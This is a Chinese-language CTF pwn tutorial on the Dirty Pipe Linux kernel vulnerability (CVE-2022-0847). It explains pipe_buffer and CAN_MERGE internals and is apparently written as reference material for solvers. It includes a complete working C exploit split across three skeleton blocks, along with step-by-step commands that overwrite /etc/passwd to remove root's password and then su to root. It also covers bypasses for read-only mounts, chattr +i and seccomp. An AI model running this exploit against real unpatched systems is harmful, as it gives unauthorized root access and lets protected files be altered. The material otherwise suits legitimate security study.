---
title: "CTF Pwn - 管道缓冲区与页缓存攻击（Dirty Pipe 家族）"
categories: ["pwn"]
topics:
  - "pipe_buffer 结构与 CAN_MERGE"
  - "splice 与页缓存页"
  - "Dirty Pipe"
  - "只读文件覆写"
  - "页缓存污染"
  - "FSOP 之外的 fd 利用"
signals:
  - "题目给内核模块或要求提权，kernel 版本在 5.8–5.16.11 之间"
  - "程序使用 pipe/splice 且能控制写入偏移"
  - "要求改写只读文件（/etc/passwd、setuid 二进制、flag 文件）"
  - "存在 fd 泄漏或可观察的页缓存行为差异"
  - "seccomp 允许 pipe/splice 但禁止 open 写入"
load_when: "目标出现上述信号、需要判断利用路线时加载本文"
---

# CTF Pwn - 管道缓冲区与页缓存攻击（Dirty Pipe 家族）

> **适用版本**：Linux 5.8+（Dirty Pipe 引入于 5.8，修复于 5.16.11/5.15.25/5.10.102）；CTF 环境多为 5.15/5.16 内核，具体行为需实测
> **最后更新**：2026-12-09
> **覆盖**：pipe_buffer 与环形缓冲、CAN_MERGE 语义、splice 引入页缓存页、Dirty Pipe 原理与完整利用、变体与缓解、CTF 题型
> **参考**：CVE-2022-0847 公开分析、pipe(7) 与 man splice、内核 pipe.c 源码片段

**与既有文章的分工**：`pwn-kernel-heap-cross-cache.md` 与 `pwn-io-file-fsop.md` 讲堆与 file_operations；`pwn-lkm-ioctl-uaf.md` 讲通用提权链。本文专攻「管道 + 页缓存」这条不经过传统堆利用的路径。

**目录**

- [识别与 Triage](#识别与-triage)
- [核心知识点](#核心知识点)
- [攻击链与解题流程](#攻击链与解题流程)
- [常见变体与绕过](#常见变体与绕过)
- [工具与脚本模板](#工具与脚本模板)
- [易错点与验证](#易错点与验证)
- [进阶方向](#进阶方向)
- [参考来源](#参考来源)

---

## 识别与 Triage

**信号一：内核版本落在受影响区间**
`uname -r` 落在 5.8 到 5.16.10 之间（含 5.15.24 及以下、5.10.101 及以下）。漏洞来自 5.8 对 `anon_pipe_buf_ops` 的合并重构：`pipe_buffer.flags` 不再在每次新建缓冲时清零。修复提交在 5.16.11 / 5.15.25 / 5.10.102。CTF 镜像常年冻在 5.15.x、5.16.x，命中率高。**版本号必须实测**，发行版可能自行回移补丁。

**信号二：要提权但完全没有堆对象**
题目给了 `.ko`、`ioctl` 接口，或直接要求 `getuid()==0`，但反汇编里既没有 kmalloc/kfree 配对，也没有 `msg_msg`、`tty_struct` 这类典型堆喷目标。此时思路应从「堆风水」切换到「页缓存污染」。

**信号三：程序里出现 pipe + splice 组合**
`strace` 或反汇编能看到 `pipe2`、`splice`、`tee`、`vmsplice`，且 `splice` 的 `off_in` 由输入控制。尤其是「`O_RDONLY` 打开目标文件 → 立刻 splice 进管道」这一模式。

**信号四：目标文件不可写却必须被改**
`/etc/passwd`、`/etc/shadow`、setuid 二进制、`/flag`，或被 `chattr +i`、只读挂载保护的路径。页缓存写入绕过 `inode_permission()` 的写检查，是少数能改它们的路径。

**信号五：seccomp 白名单只放行少数 syscall**
`seccomp-tools dump` 显示允许 `read/write/pipe/pipe2/splice`，但拒绝 `openat` 带 `O_WRONLY`。这种白名单几乎是在明示走管道。

**Triage 决策（按序命中即停）：**

1. 版本 ∈ [5.8, 5.16.11) 且能执行任意代码 → 直接 Dirty Pipe 改 `/etc/passwd` 或 setuid 二进制，再 `su` 提权。
2. 版本命中但 seccomp 只放行 pipe/splice → 用纯 syscall 极简 PoC，不依赖 `system()`、`/bin/sh`。
3. 版本已修补但题目给了内核模块 → 审计模块是否有自己的 `flags` 残留或「结构体未清零」类 bug。
4. 没有路径只有 fd → 观察页缓存可观测差异（读回、`mincore`、`/proc/<pid>/maps`），转 `pwn-io-file-fsop.md` 的 fd 路线。
5. 以上都不中 → 回退 `pwn-kernel-heap-cross-cache.md` / `pwn-lkm-ioctl-uaf.md`，不要在管道上耗时间。

---

## 核心知识点

### 1. pipe_inode_info：环形缓冲与 head/tail

管道不是一个字节流缓冲，而是一个描述「页内区间」的环形数组。默认 16 个 slot，`head`/`tail` 单调递增，取模靠 `& (ring_size - 1)`（ring_size 保证是 2 的幂）。

```c
struct pipe_inode_info {
    struct mutex mutex;
    unsigned int head;          /* 生产者：下次写落在 bufs[head & mask] */
    unsigned int tail;          /* 消费者：下次读取自 bufs[tail & mask] */
    unsigned int ring_size;     /* slot 数，默认 16 */
    struct pipe_buffer *bufs;   /* 环形数组，建管道时一次 kcalloc */
    unsigned int readers, writers;
    unsigned int files;
};
```

`head == tail` 为空，`head - tail == ring_size` 为满。每个 slot 描述「某一页里的一段数据」，一次 `write()` 跨页时会占用多个 slot。

失败分支：把管道当连续字节流，以为一次 `write` 永远追加在同一 slot 里，实际满页/跨页就换 slot，导致后续覆写偏移全算错。

### 2. pipe_buffer：五个字段决定一切

`pipe_buffer` 是漏洞的最小单元。它不持有数据，而是持有「哪个页、从哪开始、多长、能不能合并」的元信息。

```c
struct pipe_buffer {
    struct page *page;      /* 指向物理页：匿名页或文件页缓存页 */
    unsigned int offset;    /* 页内起始偏移 */
    unsigned int len;       /* 有效字节数，offset+len <= PAGE_SIZE */
    const struct pipe_buf_operations *ops;
    unsigned int flags;     /* PIPE_BUF_FLAG_CAN_MERGE = 0x10 */
    unsigned long private;
};
```

`ops` 决定释放/窃取行为；`flags` 只有一位关键——`CAN_MERGE`。整个 Dirty Pipe 就是「让一个不该带 CAN_MERGE 的 buffer 带上了这一位」。

失败分支：以为改 `bufs` 需要堆溢出。实际上你根本不用碰这结构，只要让内核自己把一个文件页塞进来，再让 flags 残留。

### 3. CAN_MERGE：匿名管道为什么能连续追加

普通 `write(pipe)` 若发现「上一个 buffer 仍可合并」，就不再新建 buffer，而是直接 `copy_page_from_iter` 到 `page + offset + len` 处，并只增大 `len`。这个优化让小块写入不必耗尽 slot。

```c
/* fs/pipe.c 的连写快路径（简化） */
if ((buf->flags & PIPE_BUF_FLAG_CAN_MERGE) &&
    offset + chars <= PAGE_SIZE) {
    ret = copy_page_from_iter(buf->page, offset, chars, from);
    if (ret == chars) {
        buf->len += chars;      /* 只加长度，不新建 slot */
        return chars;
    }
}
```

旧内核在创建匿名缓冲时显式写 `buf->flags = PIPE_BUF_FLAG_CAN_MERGE`；5.8 重构后改为只在部分路径初始化，为残留埋下伏笔。

失败分支：以为 `CAN_MERGE` 与 ops 绑定（`anon_pipe_buf_ops` 专属）。它是 buffer 上的独立标志位，与 `ops` 无关——这正是能被残留利用的原因。

### 4. splice：把页缓存页「挂」进管道而不拷贝

`splice(file_fd, &off, pipe_w, NULL, n, 0)` 走 `copy_page_to_iter_pipe()`：它 `find_get_page()` 拿到页缓存页，仅把引用挂进 `pipe_buffer`，`offset` 是页内偏移，`len` 是长度，**不发生数据拷贝**。

```c
struct page *page = find_get_page(mapping, index);
buf->page   = page;
buf->offset = offset_in_page(pos);   /* 页内偏移 */
buf->len    = chars;
buf->ops    = &page_cache_pipe_buf_ops;  /* 只读语义的 ops */
/* 5.16.11 前：这里没有 buf->flags = 0 */
```

`page_cache_pipe_buf_ops` 没有 `CAN_MERGE` 语义，read 出去是安全的；危险在于 `flags` 字段沿用 slot 旧值。

失败分支：以为 splice 会复制数据、改管道内容不影响文件。实际改的就是页缓存，落盘取决于回写，但读路径立刻可见。

### 5. 漏洞根源：flags 没有清零

触发序列只有三步：先用匿名写把每个 slot 的 `flags` 置成 `CAN_MERGE`，再把管道读空（slot 释放但 `pipe_buffer` 数组不被清零），最后 `splice` 目标文件页进同一个 slot。

```c
char buf[4096];
for (int i = 0; i < 16; i++) write(p[1], buf, sizeof buf);  /* 填满：置 CAN_MERGE */
for (int i = 0; i < 16; i++) read(p[0], buf, sizeof buf);   /* 排空：flags 残留 */
/* 此时 splice 进来的文件页 buffer 依然带 0x10 */
```

补丁正是补上这一步：`copy_page_to_iter_pipe()` 与 `push_pipe()` 里显式 `buf->flags = 0`。

失败分支：只排空一部分 slot，或中间穿插了别的 write 把 flags 覆盖掉，导致 splice 拿到的 buffer 不带 CAN_MERGE，后续 write 静默失败（返回 0 或不合并）。

### 6. write 合并路径如何越过 len 覆写

合并写入的落点是 `offset + len`，不是 `offset`。而 splice 只挂了 1 字节，`offset+len` 正好指向目标位置，`write` 的 payload 就被追加写进页缓存。

```c
loff_t off = pos - 1;                        /* 挂目标前一字节 */
splice(fd, &off, p[1], NULL, 1, 0);          /* buf: offset=pos-1, len=1 */
write(p[1], data, n);                        /* 从 offset+len = pos 开始写 */
```

注意 `offset` 是页内偏移（`pos-1 & 0xfff`），`len` 恒为 1，所以越过点就是文件偏移 `pos`。

失败分支：直接 `splice(fd, &pos, ...)` 再 write，结果覆盖的是 `pos` 之后第二段，目标字节没变——这是最常见的偏移 off-by-one。

### 7. 两个硬限制及其绕过

限制一：**不能改文件第一个字节**。splice 需要 `off = pos - 1 >= 0`，`pos = 0` 时无法构造。绕过方式是改第 2 字节起的语义位，例如把 `/etc/passwd` 的 `root:x:` 变成 `root::`（删掉密码字段）。

限制二：**不能扩页、不能跨页**。合并条件要求 `offset + chars <= PAGE_SIZE`，且目标区间不得越过页边界，否则 `write` 会走新建 buffer 的慢路径而失效。

```c
static int can_patch(off_t pos, size_t n) {
    if (pos == 0) return 0;                        /* 限制一 */
    if (((pos - 1) & 0xfff) + 1 + n > 4096) return 0;  /* 限制二 */
    return 1;
}
```

失败分支：想在文件末尾追加内容扩大文件。页缓存只能改已分配的页，`i_size` 不变，追加会落到页外并被丢弃（需实测具体文件系统行为）。

### 8. 版本判定与补丁特征

```python
def vulnerable(rel):
    a = tuple(int(x) for x in rel.split("-")[0].split(".")[:3])
    if a < (5, 8, 0):
        return False
    if a[:2] == (5, 10):
        return a < (5, 10, 102)
    if a[:2] == (5, 15):
        return a < (5, 15, 25)
    return a < (5, 16, 11)
```

补丁特征：`fs/pipe.c` 中 `copy_page_to_iter_pipe()`、`push_pipe()` 出现 `buf->flags = 0;`。若题目把内核源码或 patch 一起给了，直接 `grep -n "flags = 0" fs/pipe.c`。容器里还可以用 `cat /proc/version` 交叉验证发行版回移情况。

失败分支：只看 `uname -r` 主版本号就下结论。RHEL/Ubuntu 常把修复回移到更低的版本号上，反之自编译内核也可能漏补丁——**必须实测**（跑一次无害的 PoC 试探）。

---

## 攻击链与解题流程

### Step 1：确认版本与能力边界

**目的**：判定是否值得走页缓存路线，同时摸清 seccomp 与挂载限制。

**命令**：
```bash
uname -r; cat /proc/version
seccomp-tools dump ./challenge | head -40
cat /proc/self/status | grep -E 'CapEff|Seccomp'
```

**失败分支**：版本已修补 → 停止，转堆路线；seccomp 禁 `splice` 但放 `vmsplice` → 用用户页路径（见变体节）。

### Step 2：最小验证 PoC

**目的**：在 `/tmp` 下造一个只读文件，验证「能改、能读回」，先排除环境问题再打真目标。

**命令**：
```bash
echo "AAAA" > /tmp/t.txt && chmod 0444 /tmp/t.txt
./dirtypipe /tmp/t.txt 1 BB && cat /tmp/t.txt   # 期望 ABBA
```

**失败分支**：文件没变 → 检查 slot 是否真的排空、splice 返回值是否为 1、目标是否跨页；返回值是 `EPERM`/`EINVAL` → 版本或文件系统不支持。

### Step 3：选定目标与偏移

**目的**：把「能改页缓存」翻译成「能提权或能读 flag」。

**命令**：
```bash
grep -n '^root:' /etc/passwd
python3 -c "print(open('/etc/passwd','rb').read().find(b'root:x:'))"
file /usr/bin/su; objdump -d /usr/bin/su | head -20
```

**失败分支**：偏移落在页首或跨页 → 换目标（改 `su` 的 `.text` 里某条比较指令，或选另一个 setuid 程序）；目标被 overlay 上层占用 → 见变体节。

### Step 4：构造 payload 并触发

**目的**：一次 `splice` + 一次 `write` 完成覆写，尽量不引入多余 syscall。

**命令**：
```bash
./dirtypipe /etc/passwd 5 ':'        # root:x:0:0: → root::0:0:（免密）
su root -c 'id; cat /flag'
```

**失败分支**：改成免密后 `su` 仍要密码 → 目标行里有 PAM 强制项或 `shadow` 优先，改打 setuid 二进制；写入后被回写覆盖 → 抢在回写前读完 flag。

### Step 5：验证与固化

**目的**：确认提权结果并留下可复现记录，避免"看起来成功其实读的是旧缓存"。

**命令**：
```bash
id; cat /flag
md5sum /etc/passwd; stat -c '%y %s' /etc/passwd   # i_size 不变是正常现象
```

**失败分支**：`id` 仍是普通用户但文件内容确实变了 → 权限判定发生在更早的路径（如 `sudo` 缓存），换目标；容器内 `su` 不可用 → 直接读只读 flag 文件即可得分。

---

## 常见变体与绕过

### overlayfs 与容器场景

容器 rootfs 常是 overlayfs：`splice` 拿到的是上层（upper）文件的页缓存，改的是容器可写的副本，宿主机文件不受影响——所以容器内提权通常仍需配合 `CAP_SYS_ADMIN` 或另找逃逸点。若目标文件只在下层（lower），部分内核会把 `splice` 导向只读的下层页，写入后可能被后续 copy-up 覆盖，**需实测**。

### tmpfs / shmem

`tmpfs` 文件同样有页缓存（shmem 页），`splice` 路径可用；但 `shmem` 的 `pipe_buf_operations` 与普通文件不同，且 `offset+len` 边界行为更严格。`/dev/shm`、`/run` 下的目标值得一试，但别假设与 ext4 完全一致。

### 只读挂载与 chattr +i

页缓存写入不经过 `mnt_want_write()` 与 `inode_permission()`，所以 `ro` 挂载、`0444` 权限、`chattr +i` 都拦不住——这是本漏洞最反直觉的一点。反过来，若题目显式检查「文件是否被修改」的元数据（`mtime`、`ctime`），你可能改完内容却因时间戳暴露或校验失败。

### 首字节限制的绕过

不能写 `pos = 0`，但可以从第 2 字节动手：`/etc/passwd` 删密码字段、`.ssh/authorized_keys` 在已有 key 后追加（改首个注释字节）、setuid 二进制改 `jmp` 偏移的第二字节。凡是「首位可牺牲」的语义都能绕。

### 跨页限制的绕过

若 payload 超过一页，按页切段：每页单独「填满/排空/splice/write」，两次 write 之间不要留下未排空的 slot。段与段之间留 1 字节重叠通常更稳，避免 `offset+len` 边界判断差异。

---

## 工具与脚本模板

**PoC 骨架（一）：参数与管道准备**

```c
#define _GNU_SOURCE
#include <fcntl.h>
#include <unistd.h>
#include <string.h>
#include <stdio.h>
#include <stdlib.h>

int main(int argc, char **argv) {
    const char *path = argv[1];
    off_t pos = atoll(argv[2]);
    const char *data = argv[3];
    size_t n = strlen(data);
    int fd = open(path, O_RDONLY);
    int p[2];
    if (fd < 0 || pipe(p) < 0) return 1;
```

**PoC 骨架（二）：刷 CAN_MERGE**

```c
    char buf[4096];
    memset(buf, 'A', sizeof buf);
    for (int i = 0; i < 16; i++)          /* 填满 16 个 slot */
        write(p[1], buf, sizeof buf);
    for (int i = 0; i < 16; i++)          /* 排空，flags 残留 */
        read(p[0], buf, sizeof buf);
```

**PoC 骨架（三）：splice + write**

```c
    loff_t off = pos - 1;                  /* 挂目标前一字节 */
    ssize_t s = splice(fd, &off, p[1], NULL, 1, 0);
    if (s != 1) { perror("splice"); return 1; }
    if (write(p[1], data, n) != (ssize_t)n) {
        perror("write"); return 1;
    }
    return 0;
}
```

**pwntools 交互模板**

```python
from pwn import *
context(log_level="info")
io = process(["./dirtypipe", "/etc/passwd", "5", ":"])
io.close()
print(open("/etc/passwd").readline())      # root::0:0:root:/root:/bin/bash
```

**版本检测脚本**

```bash
uname -r
python3 -c "import platform;print(platform.release())"   # 按 5.16.11 / 5.15.25 / 5.10.102 三条修复线判定
```

---

## 易错点与验证

| 易错点 | 现象 | 纠正 |
| --- | --- | --- |
| 没有真正填满 16 个 slot | `splice` 后 `write` 返回 0，文件不变 | 用 4096 字节写 16 次（或一次写满 pipe capacity），确认 `FIONREAD` 为 65536 |
| 排空不彻底 | 部分 slot 仍是匿名 buf，覆写落到内核临时页 | 读到 `read` 返回 0 或读到已知总量为止 |
| `splice` 偏移写成 `pos` 而非 `pos-1` | 目标字节不变，后面一字节被改 | 记牢落点是 `offset+len`，`len` 恒为 1 |
| 目标跨页 | `write` 走慢路径，新建 buf，覆写消失 | 先用 `can_patch()` 判定，超页就分段 |
| 想写第 0 字节 | `splice` 返回 `EINVAL` 或根本没有前一字节 | 从第 2 字节起改语义（删密码字段等） |
| 改完立刻读回却是旧内容 | 读到的是未失效的旧映射（`mmap` 场景） | 用 `read()` 重开文件，或 `msync`/`munmap` 后再读 |
| 在 overlayfs 下打宿主机文件 | 容器内成功、宿主机无变化 | 明确目标是容器内路径；逃逸另找原语 |
| 用 `system()`/`execve` 触发 | seccomp 直接杀进程 | 全程裸 syscall，二进制里不要出现 `execve` 字面量 |

---

## 进阶方向

- 把「flags 残留」抽象成通用模式：任何 `struct` 复用未清零都可能形成同类原语，审计模块时优先搜 `kmalloc` 后未 `memset` 的路径。
- 研究 `vmsplice` + 用户页的 pipe_buffer 复用，能否在 seccomp 禁 `splice` 时仍构造页缓存写。
- 结合 `FUSE` / `overlayfs` 的 copy-up 时序，构造「写入可见但落盘被覆盖」的竞态，用于绕过内容校验。
- 关注同类 CVE 家族（页缓存/管道方向），把「读路径 vs 写路径语义不一致」作为独立攻击面建模；具体编号需按需检索确认。
- 将本路径与 `pwn-io-file-fsop.md` 的 `file_operations` 劫持串联：先污染页缓存拿到可控内容，再用 FSOP 触发执行。

---

## 参考来源

1. [Deep Analysis of the Dirty Pipe Vulnerability](https://www.aquasec.com/blog/deep-analysis-of-the-dirty-pipe-vulnerability/) — `pipe_inode_info`/`pipe_buffer` 环形缓冲、默认 16 个 slot 的深入分析，访问于 2026-12-09
2. [Pipe Buffer Internals](https://www.interruptlabs.co.uk/articles/pipe-buffer) — `pipe_buffer` 结构以 `struct page *page;` 起头的字段级讲解，访问于 2026-12-09
3. [Dirty Pipe CVE-2022-0847 利用分析](https://offsec.rokibulroni.com/blog/20-dirty-pipe-cve-2022-0847) — CAN_MERGE 残留 + splice 页缓存页 → write 合并覆写的完整链路，访问于 2026-12-09
4. [pipe(7) - Linux manual page](https://man7.org/linux/man-pages/man7/pipe.7.html) — 管道容量、原子写与阻塞语义，访问于 2026-12-09
5. [splice(2) - Linux manual page](https://man7.org/linux/man-pages/man2/splice.2.html) — `off_in`/`off_out` 语义与 `EINVAL` 条件，访问于 2026-12-09
6. [pipe(2) - Linux manual page](https://man7.org/linux/man-pages/man2/pipe.2.html) — `pipe2` 标志与 `O_NONBLOCK` 对读写路径的影响，访问于 2026-12-09
